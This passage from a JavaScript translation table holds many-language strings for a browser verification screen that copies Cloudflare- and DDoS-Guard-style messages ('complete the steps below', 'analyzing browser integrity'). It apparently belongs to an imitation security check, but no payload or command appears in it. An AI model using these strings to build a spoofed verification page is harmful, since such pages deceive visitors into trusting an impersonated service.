manusia dengan melengkapkan tindakan di bawah.',bs:'Potvrdite da ste čovjek dovršavanjem donje radnje.',be:'Пацвердзіце, што вы чалавек, выканаўшы дзеянне ніжэй.',mk:'Потврдете дека сте човек со завршување на акцијата подолу.',sl:'Potrdite, da ste človek, z izvedbo spodnjega dejanja.',sq:'Verifikoni që jeni njeri duke plotësuar veprimin më poshtë.',is:'Staðfestu að þú sért maður með því að ljúka aðgerðinni hér að neðan.',ca:'Verifiqueu que sou humà completant l\'acció de sota.',cy:'Profwch mai chi sy\'n berson trwy gwblhau\'r weithred isod.',mt:'Ivverifika li inti bniedem billi tlesti l-azzjoni hawn taħt.',af:'Bevestig dat u \'n mens is deur die onderstaande aksie te voltooi.',sw:'Thibitisha kwamba wewe ni binadamu kwa kukamilisha hatua hapo chini.',tl:'I-verify na ikaw ay tao sa pamamagitan ng pagkumpleto ng aksyon sa ibaba.',bn:'নীচের ক্রিয়াটি সম্পূর্ণ করে আপনি মানুষ তা যাচাই করুন।',ur:'نیچے دی گئی کارروائی مکمل کر کے تصدیق کریں کہ آپ انسان ہیں۔',ne:'तलको कार्य पूरा गरेर पुष्टि गर्नुहोस् कि तपाईं मानव हुनुहुन्छ।',my:'အောက်ပါလုပ်ဆောင်ချက်ဖြည့်ဆည်းကာ သင်လူတစ်ဦးဖြစ်ကြောင်း အတည်ပြုပါ။',kk:'Төмендегі әрекетті орындау арқылы адам екеніңізді растаңыз.',az:'Aşağıdakı işi tamamlayaraq insan olduğunuzu təsdiqləyin.',hy:'Հաստատեք, որ մարդ եք՝ ավարտելով ստորև բերված գործողությունը:',ka:'დაადასტურეთ, რომ ადამიანი ბრძანდებით ქვემოთ მოყვანილი მოქმედების შესრულებით.',uz:'Quyidagi amalni bajarib inson ekanligingizni tasdiqlang.',mn:'Доорх үйлдлийг хийж та хүн болохыгоо баталгаажуулна уу.'},
        cf_needs_review: {ru:'\u043d\u0435\u043e\u0431\u0445\u043e\u0434\u0438\u043c\u043e \u043f\u0440\u043e\u0432\u0435\u0440\u0438\u0442\u044c \u0431\u0435\u0437\u043e\u043f\u0430\u0441\u043d\u043e\u0441\u0442\u044c \u0432\u0430\u0448\u0435\u0433\u043e \u0441\u043e\u0435\u0434\u0438\u043d\u0435\u043d\u0438\u044f \u043f\u0435\u0440\u0435\u0434 \u043f\u0440\u043e\u0434\u043e\u043b\u0436\u0435\u043d\u0438\u0435\u043c.',uk:'\u043f\u043e\u0442\u0440\u0435\u0431\u0443\u0454 \u043f\u0435\u0440\u0435\u0432\u0456\u0440\u043a\u0438 \u0431\u0435\u0437\u043f\u0435\u043a\u0438 \u0432\u0430\u0448\u043e\u0433\u043e \u0437\u02bc\u0454\u0434\u043d\u0430\u043d\u043d\u044f \u043f\u0435\u0440\u0435\u0434 \u043f\u0440\u043e\u0434\u043e\u0432\u0436\u0435\u043d\u043d\u044f\u043c.',de:'muss die Sicherheit Ihrer Verbindung pr\xfcfen, bevor Sie fortfahren.',fr:'doit v\xe9rifier la s\xe9curit\xe9 de votre connexion avant de continuer.',es:'necesita revisar la seguridad de tu conexi\xf3n antes de continuar.',pt:'precisa de rever a seguran\xe7a da sua conex\xe3o antes de prosseguir.',it:'deve verificare la sicurezza della tua connessione prima di procedere.',nl:'moet de beveiliging van uw verbinding controleren voordat u verder gaat.',pl:'musi sprawdzi\u0107 bezpiecze\u0144stwo Twojego po\u0142\u0105czenia przed kontynuowaniem.',cs:'mus\xed zkontrolovat zabezpe\u010den\xed va\u0161eho p\u0159ipojen\xed, ne\u017e budete moci pokra\u010dovat.',sv:'m\xe5ste granska s\xe4kerheten f\xf6r din anslutning innan du forts\xe4tter.',da:'skal gennemg\xe5 sikkerheden i din forbindelse, f\xf8r du forts\xe6tter.',no:'m\xe5 gjennomg\xe5 sikkerheten i tilkoblingen din f\xf8r du fortsetter.',fi:'on tarkistettava yhteytesi turvallisuus ennen kuin voit jatkaa.',tr:'devam etmeden \xf6nce ba\u011flant\u0131n\u0131z\u0131n g\xfcvenli\u011fini incelemesi gerekiyor.',ar:'\u064a\u062d\u062a\u0627\u062c \u0625\u0644\u0649 \u0645\u0631\u0627\u062c\u0639\u0629 \u0623\u0645\u0627\u0646 \u0627\u062a\u0635\u0627\u0644\u0643 \u0642\u0628\u0644 \u0627\u0644\u0645\u062a\u0627\u0628\u0639\u0629.',zh:'\u9700\u8981\u5728\u7ee7\u7eed\u4e4b\u524d\u5ba1\u67e5\u60a8\u8fde\u63a5\u7684\u5b89\u5168\u6027\u3002',ja:'\u7b5b\u8fba\u3059\u308b\u524d\u306b\u3001\u63a5\u7d9a\u306e\u30bb\u30ad\u30e5\u30ea\u30c6\u30a3\u3092\u78ba\u8a8d\u3059\u308b\u5fc5\u8981\u304c\u3042\u308a\u307e\u3059\u3002',ko:'\uacc4\uc18d\ud558\uae30 \uc804\uc5d0 \uc5f0\uacb0 \ubcf4\uc548\uc744 \uac80\ud1a0\ud574\uc57c \ud569\ub2c8\ub2e4.',hi:'\u0906\u0917\u0947 \u092c\u0922\u093c\u0928\u0947 \u0938\u0947 \u092a\u0939\u0932\u0947 \u0906\u092a\u0915\u0947 \u0915\u0928\u0947\u0915\u094d\u0936\u0928 \u0915\u0940 \u0938\u0941\u0930\u0915\u094d\u0937\u093e \u0915\u0940 \u091c\u093e\u0901\u091a \u0915\u0930\u0928\u0940 \u0939\u094b\u0917\u0940\u0964',id:'perlu meninjau keamanan koneksi Anda sebelum melanjutkan.',vi:'c\u1ea7n xem l\u1ea1i t\xednh b\u1ea3o m\u1eadt k\u1ebft n\u1ed1i c\u1ee7a b\u1ea1n tr\u01b0\u1edbc khi ti\u1ebfp t\u1ee5c.',he:'\u05e6\u05e8\u05d9\u05da \u05dc\u05d1\u05d3\u05d5\u05e7 \u05d0\u05ea \u05d0\u05d1\u05d8\u05d7\u05ea \u05d4\u05d7\u05d9\u05d1\u05d5\u05e8 \u05e9\u05dc\u05da \u05dc\u05e4\u05e0\u05d9 \u05d4\u05de\u05e9\u05da.',fa:'\u0628\u0627\u06cc\u062f \u0627\u0645\u0646\u06cc\u062a \u0627\u062a\u0635\u0627\u0644 \u0634\u0645\u0627 \u0631\u0627 \u0642\u0628\u0644 \u0627\u0632 \u0627\u062f\u0627\u0645\u0647 \u0628\u0631\u0631\u0633\u06cc \u06a9\u0646\u06cc\u062f.',el:'χρειάζεται να ελέγξει την ασφάλεια της σύνδεσής σας πριν συνεχίσετε.',ms:'perlu menyemak keselamatan sambungan anda sebelum meneruskan.',bs:'mora pregledati sigurnost vaše veze prije nastavka.',be:'павінен праверыць бяспеку вашага злучэння перад працягам.',mk:'треба да ја прегледа безбедноста на вашата врска пред продолжување.',sl:'mora preveriti varnost vaše povezave, preden nadaljujete.',sq:'duhet të rishikojë sigurinë e lidhjes suaj para se të vazhdoni.',is:'þarf að fara yfir öryggi tengingarinnar þinnar áður en haldið er áfram.',ca:'ha de revisar la seguretat de la connexió abans de continuar.',cy:'angen adolygu diogelwch eich cysylltiad cyn parhau.',mt:'jeħtieġ jirrevedi s-sigurtà tal-konnessjoni tiegħek qabel ma tkompli.',af:'moet die sekuriteit van u verbinding hersien voordat u voortgaan.',sw:'inahitaji kukagua usalama wa muunganisho wako kabla ya kuendelea.',tl:'kailangang suriin ang seguridad ng iyong koneksyon bago magpatuloy.',bn:'এগিয়ে যাওয়ার আগে আপনার সংযোগের নিরাপত্তা পর্যালোচনা করতে হবে।',ur:'جاری رکھنے سے پہلے آپ کے کنکشن کی سیکیورٹی جانچنی ہوگی۔',ne:'जारी राख्नु अघि तपाईंको जडानको सुरक्षा समीक्षा गर्नु आवश्यक छ।',my:'ဆက်လက်မဆောင်ရွက်မီ သင်၏ချိတ်ဆက်မှု လုံခြုံရေးကို စစ်ဆေးရမည်။',kk:'жалғастырар алдында байланысыңыздың қауіпсіздігін тексеруі қажет.',az:'davam etməzdən əvvəl bağlantınızın təhlükəsizliyini nəzərdən keçirməli.',hy:'պետք է վերանայի ձեր կապի անվտանգությունը շարունակելուց առաջ:',ka:'საჭიროა თქვენი კავშირის უსაფრთხოება გადახედოს გაგრძელებამდე.',uz:'davom etishdan oldin ulanishingiz xavfsizligini ko\'rib chiqishi kerak.',mn:'үргэлжлүүлэхийн өмнө таны холболтын аюулгүй байдлыг шалгах шаардлагатай.'},
        cf_verify_btn: {ru:'\u041f\u043e\u0434\u0442\u0432\u0435\u0440\u0434\u0438\u0442\u044c',uk:'\u041f\u0456\u0434\u0442\u0432\u0435\u0440\u0434\u0438\u0442\u0438',de:'Best\xe4tigen',fr:'Confirmer',es:'Verificar',pt:'Verificar',it:'Verifica',nl:'Verifi\xebren',pl:'Zweryfikuj',cs:'Ov\u011b\u0159it',sk:'Overi\u0165',hu:'Ellen\u0151rz\xe9s',ro:'Verific\u0103',bg:'\u041f\u043e\u0442\u0432\u044a\u0440\u0434\u0438',sv:'Verifiera',da:'Bekr\xe6ft',no:'Bekreft',fi:'Vahvista',tr:'Do\u011frula',ar:'\u062a\u062d\u0642\u0642',zh:'\u9a8c\u8bc1',ja:'\u78ba\u8a8d',ko:'\ud655\uc778',hi:'\u0938\u0924\u094d\u092f\u093e\u092a\u093f\u0924 \u0915\u0930\u0947\u0902',id:'Verifikasi',vi:'X\xe1c minh',th:'\u0e22\u0e37\u0e19\u0e22\u0e31\u0e19',he:'\u05d0\u05d9\u05de\u05d5\u05ea',fa:'\u062a\u0623\u06cc\u06cc\u062f'},
        cf_additional: {ru:'\u0422\u0440\u0435\u0431\u0443\u0435\u0442\u0441\u044f \u0434\u043e\u043f\u043e\u043b\u043d\u0438\u0442\u0435\u043b\u044c\u043d\u0430\u044f \u043f\u0440\u043e\u0432\u0435\u0440\u043a\u0430',uk:'\u041f\u043e\u0442\u0440\u0456\u0431\u043d\u0430 \u0434\u043e\u0434\u0430\u0442\u043a\u043e\u0432\u0430 \u043f\u0435\u0440\u0435\u0432\u0456\u0440\u043a\u0430',de:'Zus\xe4tzliche Verifizierung erforderlich',fr:'V\xe9rification suppl\xe9mentaire requise',es:'Verificaci\xf3n adicional requerida',pt:'Verifica\xe7\xe3o adicional necess\xe1ria',it:'Verifica aggiuntiva richiesta',nl:'Aanvullende verificatie vereist',pl:'Wymagana dodatkowa weryfikacja',cs:'Vy\u017eadov\xe1no dodate\u010dn\xe9 ov\u011b\u0159en\xed',sk:'Je potrebn\xe9 dodate\u010dn\xe9 overenie',hu:'Tov\xe1bbi ellen\u0151rz\xe9s sz\xfcks\xe9ges',ro:'Este necesar\u0103 o verificare suplimentar\u0103',bg:'\u041d\u0435\u043e\u0431\u0445\u043e\u0434\u0438\u043c\u0430 \u0434\u043e\u043f\u044a\u043b\u043d\u0438\u0442\u0435\u043b\u043d\u0430 \u0432\u0435\u0440\u0438\u0444\u0438\u043a\u0430\u0446\u0438\u044f',sv:'Ytterligare verifiering kr\xe4vs',da:'Yderligere verifikation kr\xe6ves',no:'Ytterligere verifisering kreves',fi:'Lis\xe4vahvistus tarvitaan',tr:'Ek do\u011frulama gereklidir',ar:'\u0645\u0637\u0644\u0648\u0628 \u062a\u062d\u0642\u0642 \u0625\u0636\u0627\u0641\u064a',zh:'\u9700\u8981\u989d\u5916\u9a8c\u8bc1',ja:'\u8ffd\u52a0\u306e\u78ba\u8a8d\u304c\u5fc5\u8981\u3067\u3059',ko:'\ucd94\uac00 \ud655\uc778\uc774 \ud544\uc694\ud569\ub2c8\ub2e4',hi:'\u0905\u0924\u093f\u0930\u093f\u0915\u094d\u0924 \u0938\u0924\u094d\u092f\u093e\u092a\u0928 \u0906\u0935\u0936\u094d\u092f\u0915',id:'Verifikasi tambahan diperlukan',vi:'C\u1ea7n x\xe1c minh th\xeam',he:'\u05e0\u05d3\u05e8\u05e9\u05ea \u05d0\u05d9\u05de\u05d5\u05ea \u05e0\u05d5\u05e1\u05e4\u05ea',fa:'\u062a\u0623\u06cc\u06cc\u062f \u0628\u06cc\u0634\u062a\u0631 \u0644\u0627\u0632\u0645 \u0627\u0633\u062a',el:'Απαιτείται πρόσθετη επαλήθευση',ms:'Pengesahan tambahan diperlukan',bs:'Potrebna je dodatna provjera',be:'Патрэбна дадатковая праверка',mk:'Потребна е дополнителна верификација',sl:'Potrebno je dodatno preverjanje',sq:'Kërkohet verifikim shtesë',is:'Þarf er frekari staðfestingu',ca:'Cal verificació addicional',cy:'Angen dilysu ychwanegol',mt:'Meħtieġa verifika addizzjonali',af:'Addisionele verifikasie benodig',sw:'Uthibitisho wa ziada unahitajika',tl:'Kailangan ng karagdagang pag-verify',bn:'অতিরিক্ত যাচাই প্রয়োজন',ur:'اضافی تصدیق ضروری',ne:'थप प्रमाणीकरण आवश्यक',my:'နောက်ထပ် အတည်ပြုချက် လိုအပ်သည်',kk:'Қосымша растау қажет',az:'Əlavə təsdiq tələb olunur',hy:'Անհրաժեշտ է լրացուցիչ հաստատում',ka:'საჭიროა დამატებითი დადასტურება',uz:'Qo\'shimcha tasdiqlash kerak',mn:'Нэмэлт баталгаажуулалт шаардлагатай'},
        cf_complete_steps: {ru:'\u0412\u044b\u043f\u043e\u043b\u043d\u0438\u0442\u0435 \u0434\u0435\u0439\u0441\u0442\u0432\u0438\u044f \u043d\u0438\u0436\u0435',uk:'\u0412\u0438\u043a\u043e\u043d\u0430\u0439\u0442\u0435 \u0434\u0456\u0457 \u043d\u0438\u0436\u0447\u0435',de:'Schlie\xdfen Sie die Schritte unten ab',fr:'Compl\xe9tez les \xe9tapes ci-dessous',es:'Completa los pasos a continuaci\xf3n',pt:'Complete os passos abaixo',it:'Completa i passaggi di seguito',nl:'Voer de onderstaande stappen uit',pl:'Wykonaj poni\u017csze kroki',cs:'Dokon\u010dete n\xed\u017ee uveden\xe9 kroky',sk:'Dokon\u010dite nasleduj\xface kroky',hu:'Hajtsa v\xe9gre az al\xe1bbi l\xe9p\xe9seket',ro:'Finaliza\u021bi pa\u015fii de mai jos',bg:'\u0418\u0437\u043f\u044a\u043b\u043d\u0435\u0442\u0435 \u0441\u0442\u044a\u043f\u043a\u0438\u0442\u0435 \u043f\u043e-\u0434\u043e\u043b\u0443',sv:'Slutf\xf6r stegen nedan',da:'Udf\xf8r trinene nedenfor',no:'Fullfle trinnene nedenfor',fi:'Suorita alla olevat vaiheet',tr:'A\u015fa\u011f\u0131daki ad\u0131mlar\u0131 tamamlay\u0131n',ar:'\u0623\u0643\u0645\u0644 \u0627\u0644\u062e\u0637\u0648\u0627\u062a \u0623\u062f\u0646\u0627\u0647',zh:'\u8bf7\u5b8c\u6210\u4ee5\u4e0b\u6b65\u9aa4',ja:'\u4ee5\u4e0b\u306e\u624b\u9806\u3092\u5b8c\u4e86\u3057\u3066\u304f\u3060\u3055\u3044',ko:'\uc544\ub798 \ub2e8\uacc4\ub97c \uc644\ub8cc\ud558\uc138\uc694',hi:'\u0928\u0940\u091a\u0947 \u0926\u093f\u090f \u0917\u090f \u091a\u0930\u0923 \u092a\u0942\u0930\u0947 \u0915\u0930\u0947\u0902',id:'Selesaikan langkah-langkah di bawah ini',vi:'Ho\xe0n th\xe0nh c\xe1c b\u01b0\u1edbc b\xean d\u01b0\u1edbi',he:'\u05d4\u05e9\u05dc\u05dd \u05d0\u05ea \u05d4\u05e9\u05dc\u05d1\u05d9\u05dd \u05d4\u05d1\u05d0\u05d9\u05dd',fa:'\u0645\u0631\u0627\u062d\u0644 \u0632\u06cc\u0631 \u0631\u0627 \u0627\u0646\u062c\u0627\u0645 \u062f\u0647\u06cc\u062f',el:'Ολοκληρώστε τα παρακάτω βήματα',ms:'Selesaikan langkah-langkah di bawah',bs:'Dovršite korake u nastavku',be:'Выканайце крокі ніжэй',mk:'Завршете ги чекорите подолу',sl:'Dokončajte spodnje korake',sq:'Plotësoni hapat e mëposhtëm',is:'Ljúktu skrefunum hér að neðan',ca:'Completa els passos de sota',cy:'Cwblhewch y camau isod',mt:'Lesti l-passi hawn taħt',af:'Voltooi die stappe hieronder',sw:'Kamilisha hatua zilizo hapo chini',tl:'Kumpletuhin ang mga hakbang sa ibaba',bn:'নীচের পদক্ষেপগুলি সম্পন্ন করুন',ur:'نیچے دیے گئے اقدامات مکمل کریں',ne:'तलका चरणहरू पूरा गर्नुहोस्',my:'အောက်ပါအဆင့်များ ပြီးအောင်လုပ်ပါ',kk:'Төменгі қадамдарды аяқтаңыз',az:'Aşağıdakı addımları tamamlayın',hy:'Ավարտեք ստորև բերված քայլերը',ka:'შეასრულეთ ქვემოთ მოყვანილი ნაბიჯები',uz:'Quyidagi qadamlarni tugallang',mn:'Доорх алхамуудыг дуусгана уу'},
        dg_automatic: {ru:'\u042d\u0442\u043e\u0442 \u043f\u0440\u043e\u0446\u0435\u0441\u0441 \u0430\u0432\u0442\u043e\u043c\u0430\u0442\u0438\u0447\u0435\u0441\u043a\u0438\u0439. \u041f\u043e\u0434\u043e\u0436\u0434\u0438\u0442\u0435 \u043d\u0435\u0441\u043a\u043e\u043b\u044c\u043a\u043e \u0441\u0435\u043a\u0443\u043d\u0434.',uk:'\u0426\u0435\u0439 \u043f\u0440\u043e\u0446\u0435\u0441 \u0430\u0432\u0442\u043e\u043c\u0430\u0442\u0438\u0447\u043d\u0438\u0439. \u0417\u0430\u0447\u0435\u043a\u0430\u0439\u0442\u0435, \u0431\u0443\u0434\u044c \u043b\u0430\u0441\u043a\u0430.',de:'Dieser Vorgang erfolgt automatisch. Bitte warten Sie einige Sekunden.',fr:'Ce processus est automatique. Veuillez patienter quelques secondes.',es:'Este proceso es autom\xe1tico. Por favor, espera unos segundos.',pt:'Este processo \xe9 autom\xe1tico. Aguarde alguns segundos.',it:'Questo processo \xe8 automatico. Attendere qualche secondo.',nl:'Dit proces verloopt automatisch. Een moment geduld.',pl:'Ten proces jest automatyczny. Prosz\u0119 poczeka\u0107 chwil\u0119.',cs:'Tento proces prob\xedh\xe1 automaticky. Chvilku pros\xedm po\u010dkejte.',sv:'Den h\xe4r processen \xe4r automatisk. V\xe4nta n\xe5gra sekunder.',da:'Denne proces er automatisk. Vent et \xf8jeblik.',no:'Denne prosessen er automatisk. Vent noen sekunder.',fi:'T\xe4m\xe4 prosessi on automaattinen. Odota hetki.',tr:'Bu i\u015flem otomatiktir. L\xfctfen birka\xe7 saniye bekleyin.',ar:'\u0647\u0630\u0647 \u0627\u0644\u0639\u0645\u0644\u064a\u0629 \u062a\u0644\u0642\u0627\u0626\u064a\u0629. \u064a\u0631\u062c\u0649 \u0627\u0644\u0627\u0646\u062a\u0638\u0627\u0631 \u0644\u062b\u0648\u0627\u0646 \u0642\u0644\u064a\u0644\u0629.',zh:'\u6b64\u8fc7\u7a0b\u662f\u81ea\u52a8\u7684\uff0c\u8bf7\u7a0d\u5019\u3002',ja:'\u3053\u306e\u30d7\u30ed\u30bb\u30b9\u306f\u81ea\u52d5\u3067\u3059\u3002\u5c11\u3005\u304a\u5f85\u3061\u304f\u3060\u3055\u3044\u3002',ko:'\uc790\ub3d9 \ud504\ub85c\uc138\uc2a4\uc785\ub2c8\ub2e4. \uc7a0\uc2dc \uae30\ub2e4\ub824 \uc8fc\uc138\uc694.',hi:'\u092f\u0939 \u092a\u094d\u0930\u0915\u094d\u0930\u093f\u092f\u093e \u0938\u094d\u0935\u091a\u093e\u0932\u093f\u0924 \u0939\u0948\u0964 \u0915\u0943\u092a\u092f\u093e \u0915\u0941\u091b \u0938\u0947\u0915\u0902\u0921 \u092a\u094d\u0930\u0924\u0940\u0915\u094d\u0937\u093e \u0915\u0930\u0947\u0902\u0964',id:'Proses ini otomatis. Harap tunggu beberapa detik.',vi:'Qu\xe1 tr\xecnh n\xe0y t\u1ef1 \u0111\u1ed9ng. Vui l\xf2ng ch\u1edd v\xe0i gi\xe2y.',th:'\u0e01\u0e23\u0e30\u0e1a\u0e27\u0e19\u0e01\u0e32\u0e23\u0e19\u0e35\u0e49\u0e2d\u0e31\u0e15\u0e42\u0e19\u0e21\u0e31\u0e15\u0e34 \u0e42\u0e1b\u0e23\u0e14\u0e23\u0e2d\u0e2a\u0e31\u0e01\u0e04\u0e23\u0e39\u0e48',he:'\u05ea\u05d4\u05dc\u05d9\u05da \u05d6\u05d4 \u05d0\u05d5\u05d8\u05d5\u05de\u05d8\u05d9. \u05d0\u05e0\u05d0 \u05d4\u05de\u05ea\u05df \u05db\u05de\u05d4 \u05e9\u05e0\u05d9\u05d5\u05ea.',fa:'\u0627\u06cc\u0646 \u0641\u0631\u0622\u06cc\u0646\u062f \u062e\u0648\u062f\u06a9\u0627\u0631 \u0627\u0633\u062a. \u0644\u0637\u0641\u0627\u064b \u0686\u0646\u062f \u062b\u0627\u0646\u06cc\u0647 \u0635\u0628\u0631 \u06a9\u0646\u06cc\u062f.',el:'Αυτή η διαδικασία είναι αυτόματη. Περιμένετε λίγα δευτερόλεπτα.',ms:'Proses ini automatik. Sila tunggu beberapa saat.',bs:'Ovaj proces je automatski. Pričekajte nekoliko sekundi.',be:'Гэты працэс аўтаматычны. Пачакайце некалькі секунд.',mk:'Овој процес е автоматски. Почекајте неколку секунди.',sl:'Ta postopek je samodejn. Počakajte nekaj sekund.',sq:'Ky proces është automatik. Ju lutem prisni disa sekonda.',is:'Þetta ferli er sjálfvirkt. Vinsamlegast bíddu í nokkrar sekúndur.',ca:'Aquest procés és automàtic. Espereu uns moments.',cy:'Mae\'r broses hon yn awtomatig. Arhoswch ychydig eiliadau.',mt:'Dan il-proċess huwa awtomatiku. Jekk jogħġbok stenna ftit sekondi.',af:'Hierdie proses is outomaties. Wag asseblief \'n paar sekondes.',sw:'Mchakato huu ni wa kiotomatiki. Tafadhali subiri sekunde chache.',tl:'Awtomatiko ang prosesong ito. Mangyaring maghintay ng ilang segundo.',bn:'এই প্রক্রিয়াটি স্বয়ংক্রিয়। অনুগ্রহ করে কিছু সেকেন্ড অপেক্ষা করুন।',ur:'یہ عمل خودکار ہے۔ برائے کرم چند سیکنڈ انتظار کریں۔',ne:'यो प्रक्रिया स्वचालित छ। कृपया केही सेकेन्ड पर्खनुहोस्।',my:'ဤလုပ်ငန်းစဉ်သည် အလိုအလျောက်ဖြစ်သည်။ ကျေးဇူးပြု၍ စက္ကန့်အနည်းငယ် စောင့်ပါ။',kk:'Бұл процесс автоматты. Бірнеше секунд күтіңіз.',az:'Bu proses avtomatikdir. Bir neçə saniyə gözləyin.',hy:'Այս գործընթացն ավտոմատ է: Խնդրում ենք սպասել մի քանի վայրկյան:',ka:'ეს პროცესი ავტომატურია. გთხოვთ, დაელოდოთ რამდენიმე წამი.',uz:'Bu jarayon avtomatik. Iltimos, bir necha soniya kuting.',mn:'Энэ процесс автоматаар явагдана. Хэдэн секунд хүлээнэ үү.'},
        dg_analyzing: {ru:'\u0410\u043d\u0430\u043b\u0438\u0437 \u0431\u0440\u0430\u0443\u0437\u0435\u0440\u0430...',uk:'\u0410\u043d\u0430\u043b\u0456\u0437 \u0431\u0440\u0430\u0443\u0437\u0435\u0440\u0430...',de:'Browser-Integrit\xe4t wird gepr\xfcft...',fr:'Analyse de l\u2019int\xe9grit\xe9 du navigateur...',es:'Analizando la integridad del navegador...',pt:'A analisar a integridade do browser...',it:'Analisi dell\u2019integrit\xe0 del browser...',nl:'Browser-integriteit analyseren...',pl:'Analizowanie integralno\u015bci przegl\u0105darki...',cs:'Anal\xfdza integrity prohl\xede\u010de\u010de...',sv:'Analyserar webbl\xe4sarens integritet...',da:'Analyserer browserintegritet...',no:'Analyserer nettleserintegritet...',fi:'Analysoidaan selaimen eheysytt\xe4...',tr:'Taray\u0131c\u0131 b\xfct\xfcnl\xfc\u011f\xfc analiz ediliyor...',ar:'\u062c\u0627\u0631 \u062a\u062d\u0644\u064a\u0644 \u0633\u0644\u0627\u0645\u0629 \u0627\u0644\u0645\u062a\u0635\u0641\u062d...',zh:'\u6b63\u5728\u5206\u6790\u6d4f\u89c8\u5668\u5b8c\u6574\u6027...',ja:'\u30d6\u30e9\u30a6\u30b6\u306e\u6574\u5408\u6027\u3092\u5206\u6790\u4e2d...',ko:'\ube0c\ub77c\uc6b0\uc800 \ubb34\uacb0\uc131 \ubd84\uc11d \uc911...',hi:'\u092c\u094d\u0930\u093e\u0909\u0938\u0930 \u0938\u0924\u094d\u092f\u093e\u092a\u0928 \u0935\u093f\u0936\u094d\u0932\u0947\u0937\u0923...',id:'Menganalisis integritas browser...',vi:'\u0110ang ph\xe2n t\xedch t\xednh to\xe0n v\u1eb9n c\u1ee7a tr\xecnh duy\u1ec7t...',he:'\u05de\u05e0\u05ea\u05d7 \u05d0\u05ea \u05e9\u05dc\u05de\u05d5\u05ea \u05d4\u05d3\u05e4\u05d3\u05e4\u05df...',fa:'\u062f\u0631 \u062d\u0627\u0644 \u0628\u0631\u0631\u0633\u06cc \u0645\u0631\u0648\u0631\u06af\u0631 \u0634\u0645\u0627...',el:'Ανάλυση ακεραιότητας προγράμματος περιήγησης...',ms:'Menganalisis integriti pelayar...',bs:'Analiza integriteta preglednika...',be:'Аналіз цэласнасці браўзера...',mk:'Анализа на интегритетот на прелистувачот...',sl:'Analiza integritete brskalnika...',sq:'Duke analizuar integritetin e shfletuesit...',is:'Greini heilleika vafra...',ca:'Analitzant la integritat del navegador...',cy:'Dadansoddi uniondeb y porwr...',mt:'Qed janalizza l-integrità tal-brawżer...',af:'Analiseer blaaier-integriteit...',sw:'Inachambua uadilifu wa kivinjari...',tl:'Sinusuri ang integridad ng browser...',bn:'ব্রাউজার অখণ্ডতা বিশ্লেষণ করা হচ্ছে...',ur:'براؤزر کی سالمیت تجزیہ ہو رہی ہے...',ne:'ब्राउजर अखण्डता विश्लेषण गर्दैछ...',my:'ဘရောင်ဇာ ခိုင်မာမှုကို စစ်ဆေးနေသည်...',kk:'Шолғыш тұтастығын талдау...',az:'Brauzerin bütövlüyü təhlil edilir...',hy:'Վերլուծվում է դիտարկիչի ամբողջականությունը...',ka:'ბრაუზერის მთლიანობის ანალიზი...',uz:'Brauzer yaxlitligi tahlil qilinmoqda...',mn:'Хөтчийн бүрэн бүтэн байдлыг шинжилж байна...'},
        dg_continue: {ru:'\u041f\u0440\u043e\u0434\u043e\u043b\u0436\u0438\u0442\u044c',uk:'\u041f\u0440\u043e\u0434\u043e\u0432\u0436\u0438\u0442\u0438',de:'Weiter',fr:'Continuer',es:'Continuar',pt:'Continuar',it:'Continua',nl:'Doorgaan',pl:'Kontynuuj',cs:'Pokra\u010dovat',sk:'Pokra\u010dova\u0165',hu:'Tov\xe1bb',ro:'Continu\u0103',bg:'\u041f\u0440\u043e\u0434\u044a\u043b\u0436\u0438',hr:'Nastavi',sv:'Forts\xe4tt',da:'Forts\xe6t',no:'Fortsett',fi:'Jatka',tr:'Devam et',ar:'\u0645\u062a\u0627\u0628\u0639\u0629',zh:'\u7ee7\u7eed',ja:'\u7d9a\u3051\u308b',ko:'\uacc4\uc18d',hi:'\u091c\u093e\u0930\u0940 \u0930\u0916\u0947\u0902',id:'Lanjutkan',vi:'Ti\u1ebfp t\u1ee5c',th:'\u0e15\u0e48\u0e2d\u0e44\u0e1b',he:'\u05d4\u05de\u05e9\u05da',fa:'\u0627\u062f\u0627\u0645\u0647',el:'Συνέχεια',ms:'Teruskan',bs:'Nastavi',be:'Працягнуць',mk:'Продолжи',sl:'Nadaljuj',sq:'Vazhdo',is:'Halda áfram',ca:'Continua',cy:'Parhau',mt:'Kompli',af:'Gaan voort',sw:'Endelea',tl:'Magpatuloy',bn:'চালিয়ে যান',ur:'جاری رکھیں',ne:'जारी राख्नुहोस्',my:'ဆက်လက်ပါ',kk:'Жалғастыру',az:'Davam edin',hy:'Շարունակել',ka:'გაგრძელება',uz:'Davom eting',mn:'Үргэлжлүүлэх'},
        dg_verif_click: {ru:'\u0422\u0440\u0435\u0431\u0443\u0435\u0442\u0441\u044f \u043f\u0440\u043e\u0432\u0435\u0440\u043a\u0430. \u041d\u0430\u0436\u043c\u0438\u0442\u0435 \u0434\u043b\u044f \u043f\u0440\u043e\u0434\u043e\u043b\u0436\u0435\u043d\u0438\u044f.',uk:'\u041f\u043e\u0442\u0440\u0456\u0431\u043d\u0430 \u043f\u0435\u0440\u0435\u0432\u0456\u0440\u043a\u0430. \u041d\u0430\u0442\u0438\u0441\u043d\u0456\u0442\u044c \u0434\u043b\u044f \u043f\u0440\u043e\u0434\u043e\u0432\u0436\u0435\u043d\u043d\u044f.',de:'Verifizierung erforderlich. Klicken Sie zum Fortfahren.',fr:'V\xe9rification requise. Cliquez pour continuer.',es:'Se requiere verificaci\xf3n. Haz clic para continuar.',pt:'Verifica\xe7\xe3o necess\xe1ria. Clique para continuar.',it:'Verifica richiesta. Fare clic per continuare.',nl:'Verificatie vereist. Klik om door te gaan.',pl:'Wymagana weryfikacja. Kliknij, aby kontynuowa\u0107.',cs:'Vy\u017eadov\xe1no ov\u011b\u0159en\xed. Kliknut\xedm pokra\u010dujte.',sv:'Verifiering kr\xe4vs. Klicka f\xf6r att forts\xe4tta.',da:'Verifikation kr\xe6ves. Klik for at forts\xe6tte.',no:'Verifisering kreves. Klikk for \xe5 fortsette.',fi:'Vahvistus vaaditaan. Jatka napsauttamalla.',tr:'Do\u011frulama gereklidir. Devam etmek i\xe7in t\u0131klay\u0131n.',ar:'\u0645\u0637\u0644\u0648\u0628 \u062a\u062d\u0642\u0642. \u0627\u0646\u0642\u0631 \u0644\u0644\u0645\u062a\u0627\u0628\u0639\u0629.',zh:'\u9700\u8981\u9a8c\u8bc1\uff0c\u8bf7\u70b9\u51fb\u7ee7\u7eed\u3002',ja:'\u78ba\u8a8d\u304c\u5fc5\u8981\u3067\u3059\u3002\u30af\u30ea\u30c3\u30af\u3057\u3066\u7d9a\u3051\u3066\u304f\u3060\u3055\u3044\u3002',ko:'\ud655\uc778\uc774 